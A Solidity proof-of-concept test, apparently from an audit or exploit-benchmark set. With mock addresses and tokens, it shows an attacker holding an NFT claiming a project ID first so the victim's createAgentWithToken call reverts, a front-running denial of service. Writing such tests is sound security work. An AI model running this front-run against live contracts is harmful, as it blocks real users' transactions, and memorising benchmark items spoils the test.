// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_295_L08b1_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);
    string constant PROPOSAL = "proposal";
    string constant URL = "http://x";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        _setup(nft);

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");

        vm.prank(VICTIM);
        bool okBefore = _probe("victimCreateAgent", address(blueprint), _createAgentTokenCalldata(p1));
        assertTrue(okBefore, "legit op before should succeed");

        vm.prank(ATTACKER);
        blueprint.createAgentWithNFT(p2, PROPOSAL, address(0), URL, 1);

        vm.prank(VICTIM);
        bool okAfter = _probe("victimCreateAgent", address(blueprint), _createAgentTokenCalldata(p2));
        assertFalse(okAfter, "victim op after attack should revert");

        _impact("dos_blocked", 1);
    }

    function _setup(MockERC721 nft) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setNFTContractAddress(address(nft));

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        nft.mint(ATTACKER, 1);
    }

    function _createAgentTokenCalldata(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid, PROPOSAL, address(0), URL, address(mockToken)
        );
    }
}

